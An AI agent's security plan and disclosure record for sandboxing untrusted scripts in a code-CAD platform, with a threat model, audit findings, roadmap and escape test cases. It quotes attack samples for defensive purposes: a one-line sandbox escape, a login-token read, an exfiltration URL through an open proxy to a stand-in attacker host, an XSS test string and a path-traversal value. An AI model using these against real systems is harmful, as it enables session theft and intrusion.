# Safe execution of untrusted scripts: client side

| | |
|---|---|
| Dates | 2026-12-02 → (open) |
| Model | Claude Fable 5.2 (claude-fable-5-2), Claude Code agent |
| Tool | Claude Code in plan mode, then as agent |
| Human | Mark van der Net: wrote the prompts, reviewed the plan, chose the direction (one runtime, two walls), the sandbox origin (subdomain first) and the order (browser first) |
| Branch | execsafecl |
| Session transcript | kept locally; the prompts are reproduced in full below |

## Prompts (verbatim, local time)

(filled when the unit closes)

## Plan (agent output, reviewed by the human before implementation)

## Safe execution of untrusted scripts, in the browser and on the server

> Replaces the September/October 2026 version (server only). Re-evaluated 2026-12-01; client side being built on branch `execsafecl` since 2026-12-02.

### Scope of this build (asked 2026-12-02)

Client side only, in a new worktree and branch `execsafecl` (from `develop`):

1. AI disclosure record in the worktree.
2. Stage A, browser parts: A1 (no token in foreign runs), A2 (`Table.html` sanitised), A3 (handle functions gated on ownership).
3. Stage B: B1 sandbox page and transport, B3 hermetic Runner + bridge for foreign runs, B4 evaluator in the sandbox page (lifts A3), B5 result validator, B6 time limit; B2 as a Caddyfile block, not deployed.
4. Browser escape cases of §5, and the checks of §6 A and B.

Not in this build: A4, stages C to F, own runs in the sandbox (run ticket), deployment and DNS for `run.<domain>`. Commits per step with `pnpm commit:ai`, after your summary and approval.

### Context

The old plan covered the server only and chose gVisor behind a supervisor. Re-evaluated on 2026-12-01 with the question: is that still right, and can browser and server share one solution, maybe a JS engine in WASM?

Three findings:

1. **Nothing of the old Phase 0 is built.** All nine findings are open (§1). The server worker has since gained internet use (Google Sheets, 2026-11-07), reads `apps/server/data/makedb` (11-24), and there is a second anonymous entry point (`POST /fulfillments`, 11-10).
2. **The browser is the bigger live hole.** The old plan called the browser path safe by construction. That holds for our server, not for the visitor (§1).
3. **A WASM JS engine as the wall is feasible but the wrong trade for this codebase** (§3).

Decisions (2026-12-01): one runtime behind two walls; browser sandbox on a subdomain now, own domain later; browser first, then server.

**Bottom line**
- The Runner is not a sandbox and cannot be made one. Script + core + kernels are treated as one hostile unit with **no token, no network, no ambient authority**.
- That unit is the same on both sides: the hermetic Runner bundle, one I/O bridge, one result validator, one escape test suite.
- Only the outer wall differs: in the browser a separate origin (iframe + worker), on the server a disposable process in gVisor (`runsc`) behind a trusted supervisor; Firecracker/Kata when multi-host.
- No in-process JS sandbox as the boundary: not isolated-vm, vm2, node:vm, SES, and not a QuickJS guest.
- Public ad-hoc execution stays gated on the server wall plus a green escape suite.

---

### 1. Where we are today (verified in code, 2026-12-01)

The Runner compiles scripts with `new AsyncFunction(... with(scope){ 'use strict'; ${code} })` (`packages/core/src/runner/Runner.ts:1156-1189`; statements `:1482`; components with `new Function` `:1744-1761`). `'use strict'` is inert there. Escape is one line (`Object.constructor('return process')()`), and none is needed for most things: the scope exposes `_archiyou.runner` (`:466`).

#### Browser

| # | Finding | Evidence |
|---|---|---|
| B1 | **Every local run gets the viewer's 7-day login token**, also for foreign scripts. Readable with `_archiyou.runner.getActiveExecRequest().authToken`; same-origin `fetch('/api/…')` with it acts as the viewer. | `apps/editor/src/services/execution-service.ts:501`, `routes/auth.ts:35` |
| B2 | **Foreign scripts run without a click**: published configurators on mount, editor deep links (`autoRun` true), embeds. | `configurator.ts:162, 305`, `editor.ts:416-444` |
| B3 | **Script source is rebuilt with `new Function` on the main thread** when a handle is dragged or a dimension remapped; no ownership check. | `packages/ui/src/viewer/handle-param.ts:4-8`, `model-viewer.ts:2705, 3609, 3673, 3818` |
| B4 | **`Table.html()` opens as a blob page on the editor origin** (CSP allows inline script): can read `localStorage`. | `calc/Table.ts:613-629`, `data-tool.ts:258-283` |
| B5 | **Exfiltration through the open asset proxy**, which is same-origin: `/api/proxy?url=https://attacker/?x=`. | `Caddyfile:36`, `routes/proxy.ts` |
| B6 | Editor runs have no timeout (manual Stop only); configurators 10 s. No COOP/COEP, no sandboxed iframe, no second origin. | `configurator.ts:39`, `execution-service.ts:171-176` |

Already good: SVG docs and markdown go through DOMPurify; the worker is replaced when runs switch between own and foreign scripts (`execution-service.ts:183-192`); content (sheets, product data) is fetched by the host with a `RunTrust` and handed in, with stop-and-rerun (`:213-258`).

#### Server

| # | Finding | Evidence |
|---|---|---|
| S1 | **Anonymous path traversal via `kernel`**: no body schema, the value becomes a directory name in the cache. | `routes/execute.ts:41-53, 183-193`, `serverRun.ts:56`, `Library.ts:353-354` |
| S2 | **The API writes files where the worker says.** | `ExecutionManager.ts:169, 176`, `Library.ts:364-410` |
| S3 | **Secrets on the worker's disk**: whole repo mounted, with `.env` and `apps/server/data`. | `docker-compose.yml:188` |
| S4 | **"Validated" is not a snapshot**: `$component` fetches the author's latest shared version at run time. | `serverRun.ts:69`, `Runner.ts:2297-2331` |
| S5 | **Shared Redis trust domain**: the worker holds the Redis password. | `docker-compose.yml:179` |
| S6 | **Timeouts do not stop runs**; per-run state leaks (`_importAssets`, `_sharedComponentFetches`, global console swap). | `ExecutionWorker.ts:225-262`, `Runner.ts:267, 593, 1821-1831` |
| S7 | **Unrestricted egress**, now needed by the worker itself for sheets. `loadFont` fetches directly. `$component('x.js')` does `import()` of any host file; `file:` URLs are read. | `ExecutionWorker.ts:270-306`, `TextFonts.ts:71`, `Runner.ts:2068-2090`, `MaterialManager.ts:44-56` |
| S8 | **Job retention about 2.7 years** (BullMQ `age` is in seconds). | `ExecutionBroker.ts:51-52` |
| S9 | No API keys or quotas; `unitSystem` and `preset` are not in the cache key. | `Script.ts:357-378` |
| S10 | **Second anonymous entry point**: `POST /fulfillments` runs server-side and writes the cache. | `fulfillments.ts:261, 296-315` |

Already there: `cap_drop ALL`, `no-new-privileges`, `pids_limit`, memory and CPU limits on the worker (`docker-compose.yml:193-199`); `request.componentScripts` + `linkComponentScripts` for pinning; `ModuleWorkerPool` as a killable-thread pattern.

---

### 2. Threat model

Attackers submit arbitrary JS with unlimited tries, and publish scripts that other people open.

Deny:
- (a) taking over the visitor's session: token, private scripts, API calls in their name;
- (b) host or other-tenant compromise: secrets, DB, others' jobs, results, cache;
- (c) using us or the visitor as an attack platform: egress, SSRF, local network, mining;
- (d) denial of service: CPU, memory, disk, queue, a frozen tab;
- (e) cross-run leaks through warm processes or caches;
- (f) trusted code being fooled by forged outputs (files, HTML, SVG, function source).

**Axiom:** the JS layer will be escaped. The outer wall must hold, and behind it there must be nothing worth stealing and no way out.

---

### 3. Options (researched 2026-12-01)

| Option | Verdict |
|---|---|
| **QuickJS-in-WASM guest, CAD API as host functions** (Figma plugins, Shopify Functions/Javy, Vercel Run, LangChain) | Real boundary, same in browser and Node; `quickjs-wasi` is actively maintained. **Not chosen.** QuickJS has no `WebAssembly`, so kernels and the TS core (89k lines, 981+ members; scene, naming, `make.*`, docs all in TS) stay on the host and every shape becomes a handle. The membrane must also carry lambdas (`forEach`, `$pipeline` callbacks that run after the script body, `$handle().param(fn)` via `fn.toString()`), the scope proxy that names shapes on assignment, and `instanceof`. User JS runs about 45-100x slower than V8, no DevTools breakpoints (Figma keeps a second "Developer VM" for that). The binding layer is the attack surface: the isolated-vm escape (Aug 2026) and Grist's Pyodide escape (Jan 2026) were both in host glue. `setMemoryLimit` and the interrupt handler have known gaps. The server would still need an OS wall. |
| Guest engine calling the kernel WASM directly | Not practical: separate memories, wasm-bindgen/embind ABIs are JS-shaped, no Component Model in browsers. |
| SES / Hardened JS, ShadowRealm, near-membrane | Same realm; SES escapes in 2023 and 2025; no CPU or memory limit; ShadowRealm not shipped (stage 2.7). Everyone using these wraps them in an outer wall. No. |
| StarlingMonkey / jco / Component Model | Server-only in practice; jco in browsers is experimental. No. |
| `node:vm`, vm2, isolated-vm, Node `--permission`, `node:wasi` | Not boundaries. isolated-vm GHSA-864f-rcv7-6rh4 (2026-08-07) confirmed; vm2 fell again several times in 2026; n8n's sandboxes too. `--permission` is a seat belt only. |
| bubblewrap / nsjail | Needs loosening the outer container on this host. No. |
| **Browser: separate origin, iframe + worker** (CodePen, Observable, Retool, Canva, GitLab Web IDE, VS Code web) | **Chosen.** The standard for running other people's code in a page. No token or storage on that origin; CSP closes the network. |
| **Server: gVisor `runsc`** | **Chosen**, unchanged. Per-service runtime in Compose; CAD is userland CPU, so the cost is mostly at start. |
| Firecracker / Kata | Later, multi-host. 2026 CVEs in Firecracker and gVisor and "Dirty Frag" (real, container escape argued not shown) do not change the order. Keep the image OCI-generic. |
| Hosted (Cloudflare Dynamic Workers, Vercel Sandbox, Deno Sandbox, E2B, Modal) | Not now; option for burst capacity. workerd self-hosted is "not a hardened sandbox". |

Precedents: every open JS code-CAD tool (Replicad, ManifoldCAD, CascadeStudio, JSCAD) runs script + library + kernel in one worker on its own origin, with no boundary. Platforms that run other people's code use a DSL (Onshape, Zoo, OpenSCAD), manual review (ShapeDiver) or server isolation. CadHub switched CadQuery off after mining and exploits: the one code-CAD abuse case found.

Revisit QuickJS as an inner layer only if ad-hoc public execution must run where no VM-grade wall exists.

---

### 4. Design: one runtime, two walls

**Shared (in `packages/core`)**
- **Hermetic Runner**: `new Runner({ hermetic: true, bridge })`. Every I/O site goes through the bridge; direct `fetch`, `import()` of `.js` component paths and `file:` reads are refused. Sites: `$component` (`Runner.ts:2250, 2306`), `$import` (`Importer.ts:100-139`), fonts (`TextFonts.ts:71`), doc images (`docs/Image.ts:230-305`), module bundles and calls (`serverModuleStub.ts`), materials (`MaterialManager.ts:44-87`).
- **Bridge** `packages/core/src/runner/bridge.ts`: `RunnerBridge { fetchComponent, fetchAsset, fetchFont, fetchModuleBundle, callModule }`. All prefetching is already async and before the run; content keeps the existing stop-and-rerun (`result.needs`). The trusted side applies the policy: pinned components, SSRF-checked proxy, entitlements, call and byte budgets. No token is ever inside.
- **Result validator** `packages/core/src/execution/ResultValidator.ts`: schema, size and count caps, output-path grammar, requested outputs only. Nothing a script returns is evaluated or rendered as active content by trusted code.
- **Escape suite** `packages/core/tests/security/escape/*.js`: one script per case, asserted from outside by a browser harness and a server harness.

**Browser wall**
- Page `sandbox.html` on its own origin creates the runner worker and hands the editor a `MessagePort` to it. The editor wraps this as a Worker-shaped object for the factory `RunnerWorker` already accepts (`RunnerWorker.ts:127`); `terminate()` removes the iframe.
- That origin serves static files only (no `/api`, no proxy). CSP: `default-src 'none'; script-src 'self' 'unsafe-eval' 'wasm-unsafe-eval' blob:; worker-src 'self' blob:; connect-src 'self'; frame-ancestors *`.
- The bridge lives on the editor's main thread: own runs fetch with the token, foreign runs fetch public data only.
- Handle and dimension functions are evaluated in the sandbox page, never on the editor page.

**Server wall**
- **Supervisor/sandbox split.** A trusted supervisor holds Redis credentials, pulls jobs, hands each to a disposable child over pipes, enforces the wall clock with `SIGKILL`, validates every byte coming back and ignores the child's echoed `request`.
- **Hermetic sandbox image**: baked bundle of core, kernels, fonts, jsdom; no shell, uid 65534, read-only rootfs, tmpfs `/tmp`, `network_mode: none`, empty env, `pids_limit`, per-slot `mem_limit`, `--max-old-space-size`, `--permission` as an extra layer. Not `RLIMIT_AS` (V8 WASM reserves large virtual regions), not `--disallow-code-generation-from-strings` (the Runner needs `AsyncFunction`).
- **Single-use slots**: one job per process. Warm pool only if benchmarks ask for it; pre-spawned siblings get distinct uids and `hidepid=2`.
- **gVisor** around the sandbox container.
- Free-tier caps, e.g. 10 s wall, 1 GB, 25 MB outputs, ≤16 outputs, bridge ≤50 calls / 20 MB.

---

### 5. Roadmap

| Stage | Outcome | Gate |
|---|---|---|
| **A: stop-gaps** | Token theft and main-thread injection closed for foreign scripts; kernel traversal and retention fixed. | Unit tests + manual check in the browser |
| **B: browser wall** | Foreign runs in the sandbox origin, then own runs. | Browser escape cases green |
| **C: server hardening** | Existing server path safe to leave on for validated scripts. No new surface. | Unit tests + compose isolation check |
| **D: server wall** | Supervisor + hermetic child, then `runsc`. | **Full escape suite green → ad-hoc execution may launch** |
| **E: pool and scale** | Warm single-use slots if needed; Firecracker/Kata path documented. | Load test |
| **F: public API** | Appendix A: `/v1`, keys and quotas, async jobs, geometry URLs, client SDK, CLI, docs. | Staged beta |

#### Stage A: stop-gaps

- **A1 No token in foreign runs.** `execution-service.ts:501`: set `request.authToken` only for the user's own script (`isOwnScript`, the `RunTrust` used at `:216`). A foreign script that calls a server module gets the named error of `plans/SECRETS.md` §4.2. Check first which published configurators use gated modules: for those this is a visible change.
- **A2 `Table.html()`**: DOMPurify (already in `packages/ui`) before the blob is made (`data-tool.ts:258-283`).
- **A3 Handle and dimension functions**: gate `rebuildFunction` on ownership, like `param-behaviours.ts:30-55`. In foreign configurators such functions are inert until B4. Visible for a short time; the alternative is to ship A3 together with B.
- **A4 Server**: enum check for `kernel` (`execute.ts`, `serverRun.ts:56`); BullMQ `removeOnComplete/removeOnFail: { age: 86400, count: 1000 }` (`ExecutionBroker.ts:51-52`).

#### Stage B: browser wall

- **B1 Page and transport.** Second Vite entry in `apps/editor`: `sandbox.html` + `src/sandbox/sandbox-host.ts`; `src/sandbox/SandboxedWorker.ts` for the editor side. `getWorker()`/`resetWorker()` in `execution-service.ts` stay. Origin from `VITE_SANDBOX_ORIGIN`; dev uses `localhost:5173` for the editor and `127.0.0.1:5173` for the sandbox (different origins, no setup); unset means today's worker plus a console warning, for self-hosters. Both sides check `event.origin` and `event.source`; iframe `allow=""`.
- **B2 Caddy site `run.<domain>`** with only `sandbox.html` and `/assets/*` and the CSP of §4. Moving to an own registrable domain later changes the env var and this block only.
- **B3 Hermetic Runner + bridge** (§4); browser bridge in `apps/editor/src/sandbox/bridge.ts`, exposed with `Comlink.proxy`. Foreign runs first. Own runs follow once server-module calls work there: a short-lived, scoped run ticket for `/modules/:id/call` with CORS for the sandbox origin; until then own runs keep the same-origin worker.
- **B4 Evaluator in the sandbox page** for handle/dimension functions, called from `model-viewer.ts` over the port; replies checked as plain numbers/objects. Removes the A3 gate.
- **B5 Result validator** used on everything the sandbox returns.
- **B6** Default time limit for editor runs of foreign scripts (deep links), as configurators have.

#### Stage C: server hardening

- **C1 Request schema.** TypeBox `ExecuteBodySchema` in `routes/execute.ts`, parsed with `parse()` (`apps/server/src/validate.ts:17`): `kernel ∈ {mesh, brep}`, unit enums, `preset` ≤128, `outputs` ≤16 strings ≤256 parsed with `ScriptOutputPath` (no `/`, `\`, NUL, `..` in segments; category and format from the enums in `packages/core/src/execution/types.ts`). `POST /fulfillments` uses the same schema and path.
- **C2 Contain cache paths.** `Library.ts`: one `resolveInside(root, ...segments)` used in `_getScriptPath`, `checkRequestInCache`, `writeResultCache`; no `path.join` on external strings. Variant id gets `-imperial` and the preset (`Script.ts:357-378`); metric stays unsuffixed so caches stay valid.
- **C3 Stop trusting the worker's result.** `writeResultCache(request, outputs)` with the manager's own request; keep only requested outputs, rebuild paths by parsing `resolvedPath`; byte caps (`config.execution.maxOutputBytes`, 50 MB); strip `request` from the response. This becomes the shared `ResultValidator`.
- **C4 "Validated" is a snapshot.** `ScriptPublishedSchema` (`packages/core/src/ScriptSchema.ts`) gains `validatedComponents: Array<{name, versionId, codeHash}>`, pinned at validation with `componentRefs.ts`; refuse `.js` paths, URLs and `user/name:ver` refs; admin review shows the whole tree. Execution passes them as `request.componentScripts` and sets no `componentLibraryUrl`; hash mismatch gives 409 and the editor falls back to the client.
- **C5 Recycle and reset.** On timeout the worker marks itself poisoned, closes and exits (Compose restarts it). Runner resets `_sharedComponentFetches`, `_importAssets`, `_linkedComponentScripts` at the start of a top-level run. Await `connectToRedis` (`ExecutionWorker.ts:124`).
- **C6 Content moves to the API side.** Sheets fetching and `makeDbStore.resolve` leave `ExecutionWorker.ts:270-306`; `ExecutionManager` answers the worker's `needs` and re-queues, the same stop-and-rerun as the browser.
- **C7 Worker container.** Narrow read-only mounts (`node_modules`, `packages`, `apps/server`, root manifests) with tmpfs over `apps/server/data`; `read_only`, tmpfs `/tmp`; network `execution-net` (`internal: true`) with only redis, api, worker; Redis ACL user limited to `bull:execution-queue:*` (fallback: wait for the supervisor). `scripts/check-worker-env.py` also asserts mounts, `read_only`, internal networks and a wider forbidden env list.
- **C8 Docs.** `SECURITY.md:20-68` and `config.ts:114` corrected (they point at isolated-vm and call the browser path harmless).

#### Stage D: server wall

- **D1** `apps/server/src/execution/sandbox/entry.ts` (child, pipe protocol), `Supervisor.ts` (replaces the in-process Runner in `ExecutionWorker.ts`), pipe-backed `RunnerBridge`, `ResultValidator`. Still `runc`. Benchmarks: cold start, kernel init (load `meshup_bg.wasm` directly, not the base64 copy), RSS per slot.
- **D2** `Dockerfile.sandbox`, `sandbox` service with `runtime: runsc`, `network_mode: none`, read-only, per-slot uids; separate `supervisor` service.

#### Escape suite

Browser harness (Playwright):
1. token and `localStorage` not readable
2. fetch to `/api/*`, the proxy and the internet fails
3. `parent`/`top` not reachable
4. `while(true){}` ended at the deadline, next run fine
5. forged result rejected
6. handle function cannot touch the editor page
7. `Table.html` with script is inert
8. run A's globals invisible to run B after a trust switch

Server harness (`pnpm test:escape`, expected-status table per stage):
1. `process.env` empty
2. `child_process` fails, no shell
3. no `.env`, DB or repo visible
4. fetch to `redis`, `api`, `169.254.169.254`, `example.com` and DNS fail
5. `while(true){}` killed at the deadline, next job fine
6. array bomb / `WebAssembly.Memory.grow` OOM-killed, slot recovers
7. fork/spawn loop capped
8. job A's globals, `/tmp` and prototype patches invisible to job B
9. no sibling `/proc` access or kill
10. forged results rejected (traversal, 2 GB base64, 100k outputs, wrong nonce)
11. bridge abuse denied (`file://`, private IPs, redirects, non-entitled module, over budget)
12. a re-shared component does not change a validated run
13. stdout flood capped

---

### 6. Verification

- **A**: unit tests for the trust gate. In the browser, open a foreign published configurator whose script prints `_archiyou.runner.getActiveExecRequest().authToken`: undefined. `Table.html('<img src=x onerror=…>')` opens without script running. `kernel:"../../x"` gives 400.
- **B**: `pnpm dev`, editor on `localhost`, sandbox on `127.0.0.1`. A foreign configurator renders, handles drag, `$component` and `$import` work. Browser escape cases green. The network panel shows no request from the sandbox frame except its own assets. Stop and the 10 s limit still end a `while(true)`. One check in Firefox and Safari. `tsc --noEmit` and the core/editor suites.
- **C**: server unit tests and typecheck; `docker compose config | python3 apps/server/scripts/check-worker-env.py` passes and fails on a broken copy; in the running worker `.env` and `data` are absent and `fetch('https://example.com')` is blocked; a validated configurator with a Google Sheet and one with `make.db()` still render server-side; re-sharing a component does not change a validated render.
- **D**: `pnpm test:escape` fully green against the compose stack with `runsc`.

### Housekeeping

- AI disclosure record: `documentation/nlnet/ai/records/2026-12-02-safe-exec-client.md`; commits with `pnpm commit:ai`.

---

### Appendix A: API & devx design (unchanged from the September plan)

**Principle:** one execution model, many front doors. The same `request → outputs` runs in the browser (free, the user's CPU), on our servers, or behind a CDN URL.

#### Surfaces (all versioned under `/v1`)
1. **Geometry URLs** (the killer feature for web, games and frontends).
   - Example: `GET /v1/s/{user}/{script}@{version}/default/model/glb?WIDTH=120&DEPTH=40`
   - Immutable version plus canonical params give a content-addressed, `Cache-Control: immutable`, CDN-cacheable result. It drops straight into `<model-viewer src>`, three.js `GLTFLoader`, Babylon, PlayCanvas, or an `<img>` for `…/svg?view=top`.
   - Signed URLs for private scripts.
   - Pin component dependencies at publish time, and include a core build hash in the cache key.
2. **Sync run:** `POST /v1/scripts/{user}/{script}@{ver}/run {params, outputs}`, for short jobs (≤ ~10 s).
3. **Async jobs:** `POST /v1/jobs` returns `202 {id}`. Then `GET /v1/jobs/{id}`, `GET /v1/jobs/{id}/events` (SSE: logs, progress, per-output completion), optional webhooks, and `DELETE` to cancel. Supervisor `SIGKILL` makes cancellation real.
4. **Ad-hoc code:** `POST /v1/run {code, params, outputs, kernel}`. Same shapes as above; only after stage D.
5. **Introspection:**
   - `GET …/schema` gives the params as JSON Schema plus presets and available outputs. Code-declared params are captured by an introspection run at publish.
   - `POST /v1/validate {code}` does syntax, API-usage and param discovery without producing geometry.

#### Outputs are the query language
Keep `pipeline/category/[entity]/format?opts` and extend its options per audience:
- **Games/web:** `default/model/glb?uv=box&lod=0,0.5,0.1&compress=meshopt&collision=hull&up=y`
- **Fabrication:** `default/model/dxf?annotations=true`, `default/tables/cutlist/xlsx`, `default/docs/spec/pdf`, `default/nesting/sheets/svg` (a new category backed by `make.pack`)

#### Client SDK (`@archiyou/client`)
An isomorphic `run()` that picks `target: 'local' | 'remote' | 'auto'`:
- **local** uses the existing `RunnerWorker` (free, private, offline);
- **remote** uses the API;
- **auto** runs local in the browser, remote in Node/SSR/edge or for heavy jobs.

Thin wrappers on top:
- a `<archiyou-model script="user/shelf@1.2" params='{"WIDTH":120}'>` web component (UI is Lit already);
- a React hook;
- types generated from `…/schema`, so `run('user/shelf@1.2', {WIDTH: 120})` is type-checked.

#### CLI (`npx archiyou`)
- `run file.js -p WIDTH=120 -o default/model/glb > shelf.glb` executes locally in Node (the user's machine, their own risk), or `--remote`.
- `build assets.yaml` generates many variants from a manifest, for game asset pipelines and CI.
- `watch` gives live rebuilds.
- `publish` pushes a script version.

#### Docs "at your fingertips"
- Generate an API reference and an `llms.txt` / API digest from `packages/core/scripts/generate-completions.ts` (already proposed in `plans/CO_AI.md`).
- Every docs example is runnable in-page with the local runner (zero server cost).
- An MCP server (`run`, `render`, `measure`, `search_docs`) is a cheap add-on built from the same pieces, even though AI agents aren't a priority audience. Render and measure feedback measurably improves LLM CAD accuracy (build123d-mcp on CADGenBench).

#### Errors
Structured `{message, line, column, statement, stack}`, mapped back to user code by subtracting the wrapper offset. Stable error codes. Never leak host paths.

#### Keys, quotas and what "free" means
- **Truly free:** client-side execution through the SDK and CLI, plus cached geometry URLs of public scripts (near-zero marginal cost).
- **Server free tier:** an anonymous Turnstile-gated trickle, plus signed-up keys with a daily CPU-second budget.
- **Paid:** higher budgets, async jobs, private scripts, brep kernel.
- Needs a new `api_keys` table (hashed, scoped, per-key quota) and Redis-backed rate limiting and usage metering.

---

### Appendix B: Valuable applications (unchanged from the September plan; for the chosen audiences)

**1. Configurators & fabrication: highest value, closest to today.**
- **Uses:** furniture, cabinets, sheds, timber frames (`timberwallopenings.js`), stairs, fences, signage, packaging.
- **One request yields:** a GLB for the viewer, DXF/SVG for laser/CNC, cut lists and BOM tables (xlsx/json), nesting (`make.pack`, rarely offered), PDF spec and quote docs.
- **Buyers:** e-commerce makers (the "parametric Etsy" type), small manufacturers, AEC firms (pv/struct/cloudcalc modules). ShapeDiver's market, but code-first and cheaper.
- **Gaps:** STEP broken on the mesh path (`plans/MESH_STEP.md`), `obj` broken, `metrics/xlsx` throws, PDF needs jsdom on the server, `unitSystem` missing from the cache key.

**2. Game & web 3D assets.**
- **Uses:**
  - *Build time:* procedural kits (modular walls/doors/stairs, props, buildings from footprints) generated by CLI manifest in CI.
  - *Run time:* geometry URLs for user-generated or configurable content in web games and three.js sites.
- **Gaps** (meshup's `GLTFBuilder` has no UV generation):
  - UVs (box, cylindrical or triplanar projection at export);
  - PBR material mapping;
  - LODs (meshoptimizer simplify through gltf-transform, already a dependency);
  - meshopt/Draco compression;
  - collision hulls;
  - pivots, named nodes, Y-up;
  - triangle budgets.
- These fit as GLB output options; nothing new is needed in scripts.

**3. Frontend app developers.**
- **Uses:** a CAD kernel as a library. Product builders, data→3D (charts to 3D print, maps to terrain), generative design tools, education, internal engineering tools.
- **Needs:**
  - the isomorphic SDK plus web component;
  - CDN-hosted wasm (~26 MB, immutable);
  - typed params;
  - runnable docs;
  - geometry URLs for SSR and no-JS contexts.

**My ranking:** (1) is the business; (3) is distribution (and mostly free to serve, since execution happens client-side); (2) is a strong wedge once the UV/LOD/compression options exist.

---

### Sources

- Figma plugins: https://www.figma.com/blog/how-we-built-the-figma-plugin-system/ , https://www.figma.com/blog/an-update-on-plugin-security/ , https://developers.figma.com/docs/plugins/how-plugins-run/
- QuickJS: https://github.com/justjake/quickjs-emscripten , https://github.com/vercel-labs/quickjs-wasi , https://github.com/ahaoboy/js-engine-benchmark , https://vercel.com/blog/introducing-run
- Escapes in glue code: https://www.endorlabs.com/learn/ghsa-864f-rcv7-6rh4-critical-type-confusion-vulnerability-in-isolated-vm , https://www.cyera.com/research/cellbreak-grists-pyodide-sandbox-escape-and-the-data-at-risk-blast-radius , https://research.jfrog.com/post/achieving-remote-code-execution-on-n8n-via-sandbox-escape/
- JS sandboxing comparison: https://github.com/simonw/research/tree/main/javascript-sandboxing-research
- User-content origins: https://web.dev/articles/securely-hosting-user-data , https://blog.codepen.io/2019/10/03/changed-domains-for-iframe-previews/ , https://docs.retool.com/self-hosted/guides/origin-sandbox , https://chromium.googlesource.com/chromium/src/+/main/docs/process_model_and_site_isolation.md
- SES, ShadowRealm: https://github.com/endojs/endo/security/advisories , https://github.com/tc39/proposal-shadowrealm
- Server isolation: https://github.com/cloudflare/workerd , https://www.figma.com/blog/how-figma-manages-sandboxes-at-scale/ , https://vercel.com/blog/notion-workers-vercel-sandbox , https://aws.amazon.com/security/security-bulletins/2026-169-aws/ , https://northflank.com/blog/kata-containers-vs-firecracker-vs-gvisor
- Code-CAD precedents: https://github.com/sgenoud/replicad , https://github.com/elalish/manifold , https://newscrewdriver.com/2023/07/23/window-shopping-cadhub , https://help.shapediver.com/doc/are-grasshopper-script-components-supported


## Changes to the plan during the work

- The bridge is one `fetch()` the trusted side answers (`RunnerBridge.fetch`), not a method
  per kind of content. In a hermetic worker core's `fetch()` is replaced by one that asks
  the bridge for everything that is not the sandbox's own file, so core's call sites did not
  change and there is one place where a request leaves.
- A3 (gate on ownership) and B4 (evaluator in the sandbox) were built as one: the viewer
  calls script functions through an evaluator, the editor points it at the sandbox for
  scripts of other people, and without a sandbox origin such functions are not called.
- Scripts of different foreign authors do not share a worker either (found while writing
  the escape case for leftover globals).
- Browser escape case 5 (forged result) is covered by the unit tests of the result
  validator, not by the browser harness; case 3 (parent/top) is part of the token case.
- The Caddy sandbox site is in the Caddyfile commented out, with `SANDBOX_ORIGIN` in
  `.env` as the one switch for Caddy and the editor build.
- Not checked in a browser: Firefox and Safari, and the editor's own pages (a published
  configurator with handles, `$component` and `$import` against a running API).

## Review and decisions by the human

- 2026-12-01: chose "one runtime, two walls" over a QuickJS guest engine; no QuickJS spike.
- 2026-12-01: sandbox on a subdomain now, own registrable domain later.
- 2026-12-01: browser first, then server.
- 2026-12-01: asked for this plan to replace `plans/SAFE_EXEC.md`.
- 2026-12-02: asked to build the client side part in worktree and branch `execsafecl`.

## Commits

| Commit | Subject | Prompt it answers |
|---|---|---|
